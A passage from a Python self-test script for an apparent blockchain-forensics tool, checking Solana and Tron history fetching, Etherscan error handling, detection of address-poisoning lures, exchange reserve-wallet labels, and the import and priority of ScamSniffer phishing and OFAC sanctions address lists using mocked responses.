    chains.transfers = real_transfers

# ---------------------------------------------------------------- Solana depth
section("25. Solana: paged signatures, failed and v1 transactions")
SOLW = "SoLWaLLeTSoLWaLLeTSoLWaLLeTSoLWaLLeT111"
calls25 = {"pages": [], "versions": set()}
def rpc25(method, params, timeout=30):
    if method == "getSignaturesForAddress":
        opts = params[1]
        calls25["pages"].append(opts.get("before"))
        start = 0 if not opts.get("before") else int(opts["before"][1:]) + 1
        n = min(opts["limit"], 130 - start)
        return [{"signature": f"s{start + i}", "err": ({"x": 1} if (start + i) % 10 == 3 else None)}
                for i in range(max(0, n))]
    if method == "getTransaction":
        calls25["versions"].add(params[1].get("maxSupportedTransactionVersion"))
        sig = params[0]
        return {"blockTime": 1, "meta": {"err": {"InstructionError": 1} if sig == "s5" else None},
                "transaction": {"message": {"accountKeys": [], "instructions": [
                    {"program": "system", "parsed": {"type": "transfer", "info": {
                        "source": SOLW, "destination": "dest", "lamports": 10 ** 9}}}]}}}
real_rpc25, real_sig_page, real_max = sol_fetch._rpc, sol_fetch.SIG_PAGE, sol_fetch.MAX_TXS
sol_fetch._rpc, sol_fetch.SIG_PAGE, sol_fetch.MAX_TXS = rpc25, 50, 100
try:
    sigs = sol_fetch._signatures(SOLW, 100)
    check("signatures are read page after page, failed ones left out",
          len(sigs) == 100 and len(calls25["pages"]) >= 2 and not any(int(x[1:]) % 10 == 3 for x in sigs),
          f"{len(sigs)} sigs, pages {calls25['pages'][:4]}")
    rows = sol_fetch.transfers(SOLW, 20)
    check("a failed transaction moved nothing", "s5" not in {r["hash"] for r in rows} and len(rows) >= 15)
    check("version-1 transactions are asked for", calls25["versions"] == {1}, str(calls25["versions"]))
finally:
    sol_fetch._rpc, sol_fetch.SIG_PAGE, sol_fetch.MAX_TXS = real_rpc25, real_sig_page, real_max

# ---------------------------------------------------------------- first funder from the start
section("26. first funder: history read from its start")
OLDW = "TOldOldOldOldOldOldOldOldOldOld111"            # synthetic
GENESIS, RECENT = "TGenesisGenesisGenesisGenesis1111", "TRecentRecentRecentRecentRecent11"
asked26 = []
def tron26(address, limit=200, oldest=False):
    asked26.append(oldest)
    return ([{"from": GENESIS, "to": OLDW, "value": 100.0, "timestamp": 1_600_000_000, "hash": "first", "symbol": "TRX"}]
            if oldest else
            [{"from": RECENT, "to": OLDW, "value": 5.0, "timestamp": 1_790_000_000 + i, "hash": f"n{i}", "symbol": "TRX"}
             for i in range(limit)])
def native26(address, fingerprint=None, size=200):
    # newest-first reads page through native_page (add-trx-history-paging)
    asked26.append(False)
    return ([{"txID": f"n{i}", "block_timestamp": (1_790_000_000 + i) * 1000,
              "raw_data": {"contract": [{"type": "TransferContract", "parameter": {"value": {
                  "owner_address": RECENT, "to_address": OLDW, "amount": 5_000_000}}}]}}
             for i in range(size)], "more")
real_tron26 = (tron_fetch.transfers, tron_fetch.native_page)
tron_fetch.transfers, tron_fetch.native_page = tron26, native26
chains.transfers = real_transfers
try:
    store.clear()
    chains.transfers(OLDW, "tron", 200)                  # stores the latest 200: not the whole history
    ff = funder_mod.first_funder(OLDW, "tron")
    check("a busy wallet's first funder comes from the start of its history, not the latest page",
          ff and ff["funder"] == GENESIS and asked26 == [False, True], f"{ff} {asked26}")
    check("a start-of-history read is not filed as the stored history",
          not any(r["hash"] == "first" for r in store.load(chain="tron", address=OLDW)))
    store.save("tron", OLDW, [{"from": RECENT, "to": OLDW, "value": 7.0, "timestamp": 5, "hash": "all", "symbol": "TRX"}],
               complete=True)
    asked26.clear()
    ff = funder_mod.first_funder(OLDW, "tron")
    check("a complete stored history answers without the network",
          ff and ff["hash"] == "all" and asked26 == [], f"{ff} {asked26}")
finally:
    tron_fetch.transfers, tron_fetch.native_page = real_tron26
    store.clear()

# ---------------------------------------------------------------- Etherscan errors
section("27. Etherscan: an error is not an empty wallet")
from chainrecon import config as config27
from chainrecon.fetchers import etherscan as es27
class Resp27:
    def __init__(self, payload): self.payload = payload
    def raise_for_status(self): pass
    def json(self): return self.payload
NOT_ON_PLAN = {"status": "0", "message": "NOTOK",
               "result": "Free API access is not supported for this chain. Please upgrade your api plan "
                         "for full chain coverage. https://etherscan.io/apis"}
answers27 = []
real_get27, real_key27, real_sleep27 = es27.requests.get, config27.ETHERSCAN_API_KEY, es27.time.sleep
es27.requests.get = lambda url, params=None, timeout=30: Resp27(answers27.pop(0))
config27.ETHERSCAN_API_KEY, es27.time.sleep = "selftest-key", (lambda s: None)
W27 = "0x" + "27" * 20
try:
    answers27[:] = [NOT_ON_PLAN]
    try:
        es27.get_balance(W27, "bsc")
        said = "no error"
    except es27.EtherscanError as e:
        said = str(e)
    check("a chain the free plan leaves out is reported, not shown as an empty wallet",
          "paid" in said and "bsc" in said, said)
    answers27[:] = [{"status": "1", "message": "OK", "result": "5000000000000000000"}]
    check("the refusal was not cached", es27.get_balance(W27, "bsc") == 5.0)
    answers27[:] = [{"status": "0", "message": "No transactions found", "result": []}]
    check("'No transactions found' is still an empty history", es27.get_txs("0x" + "28" * 20, "eth") == [])
    answers27[:] = [{"status": "0", "message": "NOTOK", "result": "Invalid API Key"}]
    try:
        es27.get_txs("0x" + "29" * 20, "eth")
        said = "no error"
    except es27.EtherscanError as e:
        said = str(e)
    check("any other Etherscan error is raised too", "Invalid API Key" in said, said)
    es27._cache_put("eth:" + "&".join(f"{k}={v}" for k, v in sorted({
        "chainid": 1, "module": "account", "action": "txlist", "address": "0x" + "30" * 20,
        "startblock": "0", "endblock": "99999999", "page": "1", "offset": "1000", "sort": "desc"}.items())),
        NOT_ON_PLAN)
    answers27[:] = [{"status": "1", "message": "OK", "result": [{"hash": "0xok"}]}]
    check("an error cached by an older version is not served",
          es27.get_txs("0x" + "30" * 20, "eth") == [{"hash": "0xok"}])
finally:
    es27.requests.get, config27.ETHERSCAN_API_KEY, es27.time.sleep = real_get27, real_key27, real_sleep27

from chainrecon import bridges as bridges27
def txs27(address, chain="eth", limit=1000, sort="desc"):
    if chain == "base":
        raise es27.EtherscanError("Etherscan's free plan does not cover base")
    return []
real_txs27 = bridges27.etherscan.get_txs
bridges27.etherscan.get_txs = txs27
try:
    unread27 = {}
    bridges27.find_arrivals(W27, "eth", 1.0, 0, unread=unread27)
    check("crosschain names a chain it could not search instead of counting it as searched",
          list(unread27) == ["base"], str(unread27))
finally:
    bridges27.etherscan.get_txs = real_txs27

# ---------------------------------------------------------------- poisoning: what is not a lure
section("28. poisoning: a contract payout or your own wallet is not a lured payment")
from chainrecon import assess as assess28
HACK, BRIDGE28, CHILD, VICTIM = ("0x" + c * 40 for c in "4567")
rows28 = [
    # the hacker calls the bridge (0 ETH); the bridge pays out inside that same transaction
    {"from": HACK, "to": BRIDGE28, "value": 0.0, "timestamp": 100, "hash": "0xcall", "symbol": "ETH"},
    {"from": BRIDGE28, "to": HACK, "value": 173600.0, "timestamp": 100, "hash": "0xcall", "symbol": "ETH",
     "internal": True},
    # gas for a wallet the hacker set up, which later sends the money back
    {"from": HACK, "to": CHILD, "value": 1.0, "timestamp": 200, "hash": "0xgas", "symbol": "ETH"},
    {"from": CHILD, "to": HACK, "value": 4870.0, "timestamp": 300, "hash": "0xback", "symbol": "ETH"},
    # a real lure: zero-value bait to a stranger, who then pays in their own transaction
    {"from": HACK, "to": VICTIM, "value": 0.0, "timestamp": 400, "hash": "0xbait", "symbol": "ETH"},
    {"from": VICTIM, "to": HACK, "value": 10.0, "timestamp": 500, "hash": "0xpaid", "symbol": "ETH"},
]
hist28 = {HACK: rows28,
          CHILD: [rows28[2], rows28[3]],
          VICTIM: [{"from": "0x" + "8" * 40, "to": VICTIM, "value": 50.0, "timestamp": 1, "hash": "0xv0",
                    "symbol": "ETH"}, rows28[4], rows28[5]]}
def transfers28(address, chain="eth", limit=1000, oldest_first=False, asset=None, **kw):
    return [] if asset else sorted(hist28.get(address, []), key=lambda r: r["timestamp"],
                                   reverse=not oldest_first)
chains.transfers = transfers28
try:
    lured28 = poisoning.baited_payments(HACK, "eth")
    payers = {x["payer"] for x in lured28}
    check("a bridge paying out inside the address's own call is not a lured payment", BRIDGE28 not in payers)
    check("a wallet the address set up, paying it back, is not a lured payment", CHILD not in payers)
    check("a stranger paying after zero-value bait still is", payers == {VICTIM}, str(lured28))
finally:
    chains.transfers = real_transfers
check("one sender paying the same amount again is not a batch",
      assess28.repeated_amounts([(1.0, HACK)] * 5) == [])
check("the same amount from three different senders is",
      assess28.repeated_amounts([(1.0, "0x" + c * 40) for c in "abc"]) == [(1.0, 3)])
# ---------------------------------------------------------------- MEXC reserve wallets
section("29. MEXC reserve wallets and its law-enforcement portal")
from chainrecon import evidence as evidence29
MEXC_TRON = "TEPSrSYPDSQ7yXpMFPq91Fb1QEWpMkRGfn"          # from MEXC's Hacken PoR audit, 2026-10-09
MEXC_ETH = "0xd67f25ef2399a0c769b1a35634c5ce77166714db"
check("MEXC's audited reserve wallets are labelled, on Tron and EVM alike",
      labels.label_of(MEXC_TRON) == labels.label_of(MEXC_ETH) == "MEXC reserve wallet"
      and labels.type_of(MEXC_TRON) == "exchange")
check("an evidence pack for funds that reached MEXC names its law-enforcement portal",
      evidence29.LE_PORTALS.get(labels.company(labels.label_of(MEXC_TRON))) ==
      "https://www.mexc.com/support/ticket/submit/law-enforcement-requests")

# ---------------------------------------------------------------- refreshing exchange lists
section("30. refreshing exchange proof-of-reserves lists")
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "tools"))
import json
import refresh_por
BTC30 = "34yeXcv1tQSQxwNRQXfS5qvFGSKDvk7Yiu"                   # listed by Binance 2026-10-22
EVM30 = "0x28c6c06298d514db089934071355e5743bf21d60"
feed30 = [{"network": "BTC", "address": BTC30, "createTime": 1792627200000, "thirdPartyCustodianName": ""},
          {"network": "ETH", "address": EVM30, "createTime": 1760486400000, "thirdPartyCustodianName": ""},
          {"network": "BSC", "address": EVM30, "createTime": 1760486400000, "thirdPartyCustodianName": ""},
          {"network": "DOGE", "address": "DDogeDogeDoge", "createTime": 1, "thirdPartyCustodianName": ""}]
b30 = {e["key"]: e for e in refresh_por.binance(feed30, "2026-10-23")}
check("Binance: one EVM label per address, naming every network it is listed for",
      set(b30) == {BTC30, EVM30} and "listed for Ethereum, BNB Chain since 2025-10-15" in b30[EVM30]["source"]
      and b30[EVM30]["chain"] is None, str(b30.get(EVM30)))
HTX_SIGNED, HTX_CONTRACT = "0x9be5b8a7314552fa47feb1355cd5b4adc7bb7516", "0xdaa4393013f359fd63a133a3b893d311aba4e471"
csv30 = ("coin,snapshot height,balance\nBTC(All),-,1\n\ncoin,address,snapshot height,balance,message,signature\n"
         f"ETH,{HTX_SIGNED},1,484,huobi,H5uV\nUSDS-ERC20,{HTX_CONTRACT},1,480000,-,-\n"
         "DOGE,DDogeDogeDogeDogeDogeDogeDogeDoge1,1,5,-,-\n"
         f"TRX,{MEXC_TRON},1,10,-,-\n")
h30 = {e["key"]: e for e in refresh_por.htx(csv30, "2026-10-01", is_contract=lambda a: a.lower() == HTX_CONTRACT)}
check("HTX: a contract holding reserves is left out, as are chains chainrecon cannot read",
      set(h30) == {HTX_SIGNED, MEXC_TRON}, str(list(h30)))
check("HTX: whether the address came with an ownership signature is kept",
      "with an ownership signature" in h30[HTX_SIGNED]["source"]
      and "without a signature" in h30[MEXC_TRON]["source"])
check("a ligature in extracted PDF text yields every reading, for the validator to choose",
      set(refresh_por.readings("0xﬀab")) == {"0xab", "0xffab"})
table30 = ["Network", "Address", "Bitcoin", "bc1qnzf53flﬂ4a0lh00p9207c456xkk9fmgdnm6tyky",
           "Tron", MEXC_TRON, "Ethereum", "0xd67f25ef2399a0c769b1a35634c5ce77166714", "db"]
m30 = refresh_por.mexc(table30, "2026-10-09", "MEXC_PoR_Audit_20261009.pdf")
check("MEXC: addresses read from the audit table, ligatures and wrapped lines resolved by checksum",
      [e["key"] for e in m30] == ["bc1qnzf53fl4a0lh00p9207c456xkk9fmgdnm6tyky", MEXC_TRON, MEXC_ETH],
      str([e["key"] for e in m30]))
OLD30 = "1HckjUpRGcrrRAtFaaCAUaGjsPx9oYmLaZ"
src30 = "HTX proof-of-reserves snapshot 2026-09-01 on HTX's official GitHub (github.com/huobiapi/Tool-Node.js-VerifyAddress, snapshot/huobi_por.csv); listed without a signature"
text30 = ("{\n" f'  "{OLD30}": ' + json.dumps({"name": "HTX reserve wallet", "type": "exchange", "chain": "btc",
                                              "source": src30}) +
          ",\n\n" '  "0xabc": {"name": "Other", "type": "exchange"}\n}\n')
new30, gone30, renew30 = refresh_por.diff(json.loads(text30), "htx", list(h30.values()))
check("an address no longer listed is found, new ones are found",
      gone30 == [OLD30] and {e["key"] for e in new30} == set(h30), f"{gone30} {[e['key'] for e in new30]}")
out30 = refresh_por.apply(text30, "htx", new30, gone30, "2026-10-23", "2026-10-01")
j30 = json.loads(out30)
check("applied: the old label stays, marked as possibly retired; the new ones are added",
      "not in the 2026-10-01 list, so possibly retired" in j30[OLD30]["source"]
      and all(k in j30 for k in h30) and j30[MEXC_TRON]["added"] == "2026-10-23")
check("refreshing again does not mark it twice",
      refresh_por.diff(j30, "htx", list(h30.values())) == ([], [], []))

# ---------------------------------------------------------------- Bybit from its Hacken audit
section("32. Bybit reserve wallets from its Hacken audit; TON keys in one spelling")
from chainrecon import addresses as addresses32
BY_TRON_OLD, BY_TRON_GONE = "TQVxjVy2sYt4at45ezD7VG4H6nQZtsua5C", "TBpr1tQ5kvoKMv85XsCESVavYo4oZZdWpY"
BY_EVM = "0x18673311fec54ac2244a602e6d91845553d24e62"             # from Bybit's 2026-09-23 audit
BY_TON_UQ = "UQA4Po_6cQFtlGI5CENqKENLYtREeZpmpwwSV13dn73to24y"
BY_TON_EQ = addresses32.ton_friendly(BY_TON_UQ, bounceable=True)
table32 = ["Network", "Address", "Arbitrum", BY_EVM, "Ethereum", BY_EVM, "Arbitrum", "Nova",
           "0x" + "ab" * 20, "TON", BY_TON_EQ, "Tron", BY_TRON_OLD]
b32 = refresh_por.bybit(table32, "2026-09-23", "Bybit_PoR_Audit_2026_Sep_23.pdf")
k32 = {e["key"]: e for e in b32}
check("an EVM address listed for several networks is one label naming them all",
      "listed for Ethereum, Arbitrum" in k32[BY_EVM]["source"] and k32[BY_EVM]["name"] == "Bybit reserve wallet",
      str(k32.get(BY_EVM)))
check("a network this tool does not know (Arbitrum Nova, split over two lines) adds nothing",
      "0x" + "ab" * 20 not in k32)
check("a TON address is stored in the canonical spelling lookups use", BY_TON_UQ in k32 and BY_TON_EQ not in k32)
check("the snapshot date is read from either report-name style",
      refresh_por.report_date("Bybit_PoR_Audit_2026_Sep_23.pdf") == "2026-09-23"
      and refresh_por.report_date("MEXC_PoR_Audit_20261009.pdf") == "2026-10-09")
legacy32 = ("Bybit proof-of-reserves address list, Dec 2022 (static.bycustody.com/download/app/bybit_por_202212.csv, "
            "linked from Bybit's help center); may since be retired")
text32 = "{\n" + ",\n".join(
    f'  "{a}": ' + json.dumps({"name": "Bybit (2022 reserve list)", "type": "exchange", "chain": "tron",
                              "source": legacy32, "source_kind": "self-published", "added": "2026-09-23"})
    for a in (BY_TRON_OLD, BY_TRON_GONE)) + "\n}\n"
new32, gone32, renew32 = refresh_por.diff(json.loads(text32), "bybit", b32)
check("a wallet from the 2022 list still listed is renewed, one no longer listed is retired",
      [e["key"] for e in renew32] == [BY_TRON_OLD] and gone32 == [BY_TRON_GONE]
      and {e["key"] for e in new32} == {BY_EVM, BY_TON_UQ}, f"{renew32} {gone32}")
j32 = json.loads(refresh_por.apply(text32, "bybit", new32, gone32, "2026-10-24", "2026-09-23", renew32))
check("renewed: the current list's name and source, the original date",
      j32[BY_TRON_OLD]["name"] == "Bybit reserve wallet" and "Hacken" in j32[BY_TRON_OLD]["source"]
      and j32[BY_TRON_OLD]["added"] == "2026-09-23")
check("retired: the 2022 label stays, marked", "not in the 2026-09-23 list" in j32[BY_TRON_GONE]["source"])
check("a TON label is found whichever spelling the address is written in",
      labels.label_of(BY_TON_EQ) == labels.label_of(BY_TON_UQ) == "Bybit reserve wallet")

# ---------------------------------------------------------------- downloaded label lists
section("31. downloaded lists: ScamSniffer phishing, OFAC; a payment to a listed address")
from chainrecon import drain as drain31
from chainrecon.labels import bulk as bulk31
from pathlib import Path
from typer.testing import CliRunner
PHISH, BOTH, SANC = ("0x" + c * 40 for c in "dec")
class Resp31:
    def __init__(self, text): self.text = text
    def raise_for_status(self): pass
    def json(self): return json.loads(self.text)
answers31 = {}
real_get31, real_imported31, real_db31 = labels.requests.get, labels._IMPORTED, bulk31.DB_PATH
labels.requests.get = lambda url, timeout=30: (
    (_ for _ in ()).throw(answers31[url]) if isinstance(answers31.get(url), Exception) else Resp31(answers31[url]))
dir31 = Path(tempfile.mkdtemp())
labels._IMPORTED = dir31 / "imported_labels.json"
bulk31.DB_PATH = dir31 / "bulk_labels.sqlite"
bulk31._reset()
SS_URL, OFAC_URL = labels.SOURCES[0]["url"], labels.ofac_url("ETH")
answers31.update({labels.ofac_url(t): "" for t in labels.OFAC_TICKERS})   # other tickers: empty
TP_URL = next(s for s in labels.SOURCES if s["format"] == "tagpacks")["url"]
answers31[TP_URL] = labels.requests.ConnectionError("not in this section")
EL_URL = next(s for s in labels.SOURCES if s["format"] == "eth-labels-csv")["url"]
answers31[EL_URL] = labels.requests.ConnectionError("not in this section")
WA_URL = next(s for s in labels.SOURCES if s["format"] == "wallet-attribution-csv")["url"]
answers31[WA_URL] = labels.requests.ConnectionError("not in this section")
RW_URL = next(s for s in labels.SOURCES if s["format"] == "ransomwhere-json")["url"]
answers31[RW_URL] = labels.requests.ConnectionError("not in this section")
POOLS_URL = next(s for s in labels.SOURCES if s["format"] == "mempool-pools-json")["url"]
answers31[POOLS_URL] = labels.requests.ConnectionError("not in this section")
OLD_PHISH = "0x" + "ab" * 20
try:
    # an older version's file: a sourced ScamSniffer entry, an OFAC entry with
    # no source and no list name, and one from a list this version does not know
    labels._IMPORTED.write_text(json.dumps({
        OLD_PHISH: {"name": "Phishing (ScamSniffer blacklist)", "type": "scam",
                    "source": "ScamSniffer phishing address blacklist, downloaded 2026-01-02",
                    "source_kind": "research", "list": labels.SOURCES[0]["name"]},
        "0x" + "f" * 40: {"name": "OFAC SDN (sanctioned)", "type": "sanctioned"},
        "0x" + "cd" * 20: {"name": "Some old list", "type": "scam", "source": "an old list",
                           "source_kind": "community", "list": "Old list"}}))
    labels._KNOWN.clear()
    old31 = labels.lookup(OLD_PHISH)
    check("an older version's imported_labels.json is migrated into the database once",
          not labels._IMPORTED.exists() and labels._IMPORTED.with_name("imported_labels.json.migrated").exists()
          and old31 is not None and old31["type"] == "scam" and old31["dataset"] == "scamsniffer"
          and old31["added"] == "2026-01-02" and old31["licence"] == "GPL-3.0", str(old31))
    legacy31 = labels.lookup("0x" + "cd" * 20)
    check("an entry from an unknown list keeps its own source as upstream",
          legacy31 is not None and legacy31["dataset"] == labels.LEGACY_DATASET
          and legacy31["upstream"] == "an old list" and legacy31["strength"] == 1, str(legacy31))
    check("a migrated OFAC entry without a list name joins the OFAC dataset",
          labels.type_of("0x" + "f" * 40) == "sanctioned"
          and labels.lookup("0x" + "f" * 40)["dataset"] == "ofac-0xb10c")
    answers31.update({SS_URL: json.dumps([PHISH, BOTH, "not-an-address"]), OFAC_URL: f"# list\n{BOTH}\n{SANC}\n"})
    up31 = labels.update()
    res31 = dict((n, c) for n, c, e, _ in up31)
    labels._KNOWN.clear()
    check("ScamSniffer's address list is said to be frozen upstream since February 2024 (add-scamsniffer-domains 2.3)",
          "not updated upstream since February 2024" in up31[0][3]
          and "not updated upstream since February 2024" in labels.lookup(PHISH)["source"]
          and labels.lookup(PHISH)["strength"] == 2 and labels.type_of(PHISH) == "scam", str((up31[0], labels.lookup(PHISH))))
    why31 = " ".join(CliRunner().invoke(__import__("chainrecon.cli").cli.app, ["labels", "why", PHISH]).output.split())
    check("labels why shows the frozen-list source line", "not updated upstream since February 2024" in why31, why31[:600])
    check("ScamSniffer's JSON list and OFAC's text list are both read",
          list(res31.values())[:2] == [2, 2], str(res31))
    check("a phishing address is labelled as such, with its source",
          labels.type_of(PHISH) == "scam" and "ScamSniffer" in labels.lookup(PHISH)["source"])
    check("where both lists name an address, the sanctions label wins", labels.type_of(BOTH) == "sanctioned")
    check("an older version's unsourced entry is replaced, not left behind",
          labels.lookup("0x" + "f" * 40) is None)
    rows31 = bulk31.imported_rows(BOTH)
    check("one address can hold two datasets, each with its provenance",
          [(r["dataset"], r["licence"], r["strength"], r["kind"]) for r in rows31]
          == [("ofac-0xb10c", "MIT; US-Gov public record", 3, "attribution"),
              ("scamsniffer", "GPL-3.0", 2, "attribution")]
          and all(r["imported_at"] for r in rows31)
          and rows31[0]["upstream"] == "US Treasury OFAC SDN list" and rows31[1]["upstream"] == "",
          str(rows31)[:300])
    import chainrecon.cli as cli31
    run31 = CliRunner()
    out_phish31 = run31.invoke(cli31.app, ["label", PHISH]).output
    out_sanc31 = run31.invoke(cli31.app, ["label", SANC]).output
    check("ScamSniffer and OFAC ETH labels still answer `chainrecon label`",
          "Phishing (ScamSniffer blacklist)" in out_phish31 and "risk 85/100" in out_phish31
          and "OFAC SDN (sanctioned)" in out_sanc31 and "risk 100/100" in out_sanc31,
          out_phish31 + out_sanc31)
    ev31 = audit.evidence(PHISH)
    check("labels why explains an imported label",
          ev31["known"] and ev31["strength"] == 2 and "ScamSniffer" in ev31["source"], str(ev31)[:200])
    # ScamSniffer takes PHISH off its list; OFAC is unreachable this time
    answers31.update({SS_URL: json.dumps([BOTH]), OFAC_URL: labels.requests.ConnectionError("down")})
    labels.update()
    labels._KNOWN.clear()
    check("an address taken off a list loses its label", labels.lookup(PHISH) is None)
    check("a list that could not be fetched keeps its labels, and still outranks the other",
          labels.type_of(SANC) == "sanctioned" and labels.type_of(BOTH) == "sanctioned")
    answers31.update({SS_URL: "[]"})
    labels.update()
    labels._KNOWN.clear()
    check("an empty answer does not wipe a list", labels.lookup(BOTH) is not None)
    VICTIM31 = "0x" + "9a" * 20
    answers31.update({SS_URL: json.dumps([PHISH]), OFAC_URL: labels.requests.ConnectionError("down")})
    labels.update()
    labels._KNOWN.clear()
    flagged31 = drain31._flagged([
        {"from": VICTIM31, "to": PHISH, "value": 0.1, "symbol": "WETH", "timestamp": 1736041260, "hash": "0xp"},
        {"from": VICTIM31, "to": "0x" + "77" * 20, "value": 1.0, "symbol": "ETH", "timestamp": 1, "hash": "0xok"}])
    check("check names a payment to a listed phishing address, and nothing else",
          [(f["address"], f["type"], f["amounts"]) for f in flagged31] == [(PHISH, "scam", {"WETH": 0.1})],
          str(flagged31))
finally:
    labels.requests.get, labels._IMPORTED, bulk31.DB_PATH = real_get31, real_imported31, real_db31
    bulk31._reset()
    labels._KNOWN.clear()

# ---------------------------------------------------------------- lookup priority
section("38. which label is shown when several sources know an address")
import sqlite3 as sqlite38
dir38 = Path(tempfile.mkdtemp())
real_imported38, real_db38, real_ts38 = labels._IMPORTED, bulk31.DB_PATH, labels.tronscan.lookup
labels._IMPORTED = dir38 / "imported_labels.json"
bulk31.DB_PATH = dir38 / "bulk_labels.sqlite"
bulk31._reset()
# one fixture dataset per tier and strength: name, source kind, strength, kind, type
FIX38 = {"fx-official": ("Official", "official-list", 3, "attribution", "sanctioned"),
         "fx-self": ("Self", "self-published", 3, "attribution", "exchange"),
         "fx-research": ("Research", "research", 2, "attribution", "scam"),
         "fx-community": ("Community", "community", 1, "attribution", "scam"),
         "fx-heur": ("Heuristic", "", 0, "heuristic", "mixer")}
(ALL38, SELF38, OKX38, R2_38, C1_38, H0_38, HP38, P1_38, KN38) = ("0x" + c * 40 for c in "123456789")
HT38 = "T" + "R" * 33
HOLD38 = {"fx-official": [ALL38, KN38],
          "fx-self": [ALL38, SELF38],
          "fx-research": [ALL38, SELF38, OKX38, R2_38],
          "fx-community": [ALL38, OKX38, R2_38, C1_38, P1_38],
          "fx-heur": [ALL38, C1_38, H0_38, HP38, HT38]}
try:
    for ds38, (name38, sk38, st38, kind38, typ38) in FIX38.items():
        bulk31.replace_dataset(
            {"dataset": ds38, "title": name38, "source": f"{name38} fixture", "source_kind": sk38,
             "url": "", "licence": "test", "imported_at": "2026-11-16"},
            [{"key": a, "chain": "", "name": name38, "type": typ38, "category": "",
              "upstream": "", "licence": "test", "imported_at": "2026-11-16", "lastmod": "",
              "confidence": "", "strength": st38, "kind": kind38, "actor": ""}
             for a in HOLD38[ds38]])
    c38 = sqlite38.connect(bulk31.DB_PATH)
    with c38:                                      # OKX's signed set, as import_okx stores it
        c38.executemany("INSERT INTO labels VALUES (?, 'eth', 'okx')", [(ALL38,), (SELF38,), (OKX38,)])
        c38.execute("INSERT INTO sets VALUES ('okx', 'OKX deposit address', 'exchange', 'deposit', "
                    "'OKX fixture', 'self-published', '2026-09-08', '', 3, 0, 'okex')")
    c38.close()
    bulk31._reset()
    labels._KNOWN.clear()
    labels._load()
    labels._KNOWN[KN38] = {"name": "Curated", "type": "exchange", "source": "known.json fixture",
                           "source_kind": "research"}
    labels._PARTIAL[:] = [{"prefix": HP38[:10], "suffix": HP38[-4:], "name": "Partial", "type": "scam"},
                          {"prefix": P1_38[:10], "suffix": P1_38[-4:], "name": "Partial", "type": "scam"}]
    labels.tronscan.lookup = lambda a: ({"name": "Explorer tag", "type": "service",
                                         "source": "Tronscan fixture"} if a == HT38 else None)
    shown38 = {a: labels.label_of(a) for a in
               (ALL38, SELF38, OKX38, R2_38, C1_38, H0_38, HP38, P1_38, KN38, HT38)}
    check("known.json wins over an official list", shown38[KN38] == "Curated", str(shown38))
    check("an official list wins over every other source", shown38[ALL38] == "Official", str(shown38))
    check("a self-published set wins over OKX and over research",
          shown38[SELF38] == "Self", str(shown38))
    check("OKX's signed set wins over other attribution of any strength",
          shown38[OKX38] == "OKX deposit address", str(shown38))
    check("among other attribution the stronger source wins", shown38[R2_38] == "Research", str(shown38))
    check("a strength-1 label is shown when nothing stronger knows the address",
          shown38[C1_38] == "Community" and labels.lookup(C1_38)["strength"] == 1, str(shown38))
    check("an exact strength-1 label wins over a partial match", shown38[P1_38] == "Community", str(shown38))
    check("a heuristic row is never shown as the label",
          shown38[H0_38] == "" and labels.type_of(H0_38) == "unknown"
          and not audit.evidence(H0_38)["known"], str(shown38))
    check("behind a heuristic row, a partial match and an explorer tag are still shown",
          shown38[HP38] == "Partial" and shown38[HT38] == "Explorer tag", str(shown38))
    check("labels why explains the label that is shown",
          [audit.evidence(a)["name"] for a in (ALL38, SELF38, OKX38, R2_38)]
          == ["Official", "Self", "OKX deposit address", "Research"])
finally:
    labels._IMPORTED, bulk31.DB_PATH, labels.tronscan.lookup = real_imported38, real_db38, real_ts38
    bulk31._reset()
    labels._KNOWN.clear()

# ---------------------------------------------------------------- OFAC, every ticker
section("39. OFAC: every ticker, addresses on chains ChainRecon traces")
import chainrecon.cli as cli39
dir39 = Path(tempfile.mkdtemp())
real_get39, real_imported39, real_db39 = labels.requests.get, labels._IMPORTED, bulk31.DB_PATH
labels._IMPORTED = dir39 / "imported_labels.json"
bulk31.DB_PATH = dir39 / "bulk_labels.sqlite"
bulk31._reset()
# real entries from the 0xB10C lists (US-Gov public record), one per shape
BTC39, ETH39, TRX39 = ("123WBUDmSJv4GctdVEz6Qq6z8nXSKrJ4KX", "0x175d44451403Edf28469dF03A9280c1197ADb92c",
                       "TA3rH2A7iHnm6pKH8gr9cK1EZnShnmZdFg")
USDT_E39, USDT_T39, USDT_O39 = ("0x19aa5fe80d33a56d56c78e82ea5e50e5d80b4dff", "TA3941uFAvmVibSkQ6fMJXxmaSNovX86mz",
                                "16iWn2J1McqjToYLHSsAyS6En3QA8YQ91H")
LTC39, SOL39 = "LNf2JDiuunBz7GMDKFYHN4rq5meXWxiwfb", "42RLPACwZPx3vYYmxSueqsogfynBDqXK298EDsNoyoHi"
XMR39 = ["44dZUJ7w1T3fKAvFW8XyXUVoAGSbFvXef2wcbnsjNKGWYorpLJBjth5VKSFhLGkpYKJb2J341tdZHBnbpv72WL7e8zuxfR2",
         "45ezvPejNsKYntjhyyeb7fbfzi1sxYQozc5Ffseh8jPGW4JZQQVXykNTfK5uGFiij7Hp3qPv3T5HCR7F3Fnmz2mzE1aKQwo"]
MIS39 = "TUCsTq7TofTCJRRoHk6RvhMoS2mJLm5Yzq"       # a Tron address filed under XBT in the SDN
BADBTC39 = BTC39[:-1] + ("Y" if BTC39[-1] != "Y" else "Z")     # checksum broken
answers39 = {labels.ofac_url(t): "" for t in labels.OFAC_TICKERS}
answers39.update({
    labels.SOURCES[0]["url"]: "[]",
    labels.ofac_url("XBT"): f"{BTC39}\n{BADBTC39}\n{MIS39}\n",
    labels.ofac_url("ETH"): f"{ETH39}\n",
    labels.ofac_url("TRX"): f"{TRX39}\n",
    labels.ofac_url("USDT"): f"{ETH39}\n{USDT_E39}\n{USDT_O39}\n{USDT_T39}\n",
    labels.ofac_url("LTC"): f"{LTC39}\n", labels.ofac_url("SOL"): f"{SOL39}\n",
    labels.ofac_url("XMR"): "\n".join(XMR39) + "\n",
    labels.ofac_url("ZEC"): labels.requests.ConnectionError("down"),
    TP_URL: labels.requests.ConnectionError("not in this section"),
    EL_URL: labels.requests.ConnectionError("not in this section"),
    WA_URL: labels.requests.ConnectionError("not in this section"),
    RW_URL: labels.requests.ConnectionError("not in this section"), POOLS_URL: labels.requests.ConnectionError("not in this section"),
})
answers39.setdefault(POOLS_URL, labels.requests.ConnectionError("not in this section"))
labels.requests.get = lambda url, timeout=30: (
    (_ for _ in ()).throw(answers39[url]) if isinstance(answers39.get(url), Exception) else Resp31(answers39[url]))
try:
    res39 = {n: (c, e, note) for n, c, e, note in labels.update()}
    ofac39 = res39[labels.SOURCES[1]["name"]]
